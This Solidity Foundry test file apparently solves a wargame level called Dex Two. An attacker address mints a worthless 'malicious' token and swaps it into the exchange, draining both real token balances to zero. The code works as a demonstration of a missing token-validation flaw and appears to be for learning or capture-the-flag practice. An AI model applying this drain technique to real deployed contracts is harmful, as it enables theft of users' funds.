//SPDX-License-Identifier: MIT

pragma solidity ^0.8.0;

import {Test} from "forge-std/Test.sol";
import {DeployDex2} from "../script/DeployDex2.s.sol";
import {DexTwo, SwappableTokenTwo} from "../src/Dex2.sol";
import {MaliciouseToken} from "../src/MaliciouseToken.sol";

contract TestDex2 is Test {
    DeployDex2 deploy;
    DexTwo dex2;
    SwappableTokenTwo _token1;
    SwappableTokenTwo _token2;
    MaliciouseToken _mtoken;

    address owner = makeAddr("owner");
    address spider = makeAddr("spider");

    uint256 constant INITIAL_VALUE = 110;

    function setUp() public {
        deploy = new DeployDex2();
        dex2 = deploy.run();

        vm.startPrank(owner);
        _token1 = new SwappableTokenTwo(address(dex2), "SToken1", "ST1", INITIAL_VALUE);
        _token1.approve(owner, address(dex2), 100);
        _token2 = new SwappableTokenTwo(address(dex2), "SToken2", "ST2", INITIAL_VALUE);
        _token2.approve(owner, address(dex2), 100);

        //SPIDER SETUp
        _token1.transfer(spider, 10);
        _token2.transfer(spider, 10);
        //DEX setUp
        dex2.setTokens(address(_token1), address(_token2));
        dex2.add_liquidity(address(_token1), 100);
        dex2.add_liquidity(address(_token2), 100);
        vm.stopPrank();

        vm.startPrank(spider);
        _token1.approve(address(dex2), 10);
        _token2.approve(address(dex2), 10);
        vm.stopPrank();

        vm.startPrank(spider);
        _mtoken = new MaliciouseToken();
        _mtoken.mint(spider, 200);
        _mtoken.approve(address(dex2), 200);
        _mtoken.transfer(address(dex2), 1);
        vm.stopPrank();
    }

    function test_balanceCheck() public {
        uint256 spider_balance_of_token1 = _token1.balanceOf(spider);
        uint256 spider_balance_of_token2 = _token2.balanceOf(spider);
        uint256 spider_balance_of_mtoken = _mtoken.balanceOf(spider);
        uint256 dex2_balance_of_token1 = _token1.balanceOf(address(dex2));
        uint256 dex2_balance_of_token2 = _token2.balanceOf(address(dex2));

        assertEq(spider_balance_of_token1, 10);
        assertEq(spider_balance_of_token2, 10);
        assertEq(spider_balance_of_mtoken, 200);
        assertEq(dex2_balance_of_token1, 100);
        assertEq(dex2_balance_of_token2, 100);
    }

    function test_maliciouseTokenExploit() public {
        //Arrange
        uint256 balance_of_dex2_token1 = _token1.balanceOf(address(dex2));
        uint256 balance_of_dex2_token2 = _token2.balanceOf(address(dex2));
        uint256 balance_of_spider_token1 = _token1.balanceOf(spider);
        uint256 balance_of_spider_token2 = _token2.balanceOf(spider);
        uint256 balance_of_spider_mtoken = _mtoken.balanceOf(spider);
        //Act
        vm.startPrank(spider);
        dex2.swap(address(_mtoken), address(_token1), 1);
        dex2.swap(address(_mtoken), address(_token2), 2);
        uint256 final_balance_of_dex2_token1 = _token1.balanceOf(address(dex2));
        uint256 final_balance_of_dex2_token2 = _token2.balanceOf(address(dex2));

        vm.stopPrank();
        //Assert
        assertEq(final_balance_of_dex2_token1, 0);
        assertEq(final_balance_of_dex2_token2, 0);
    }
}
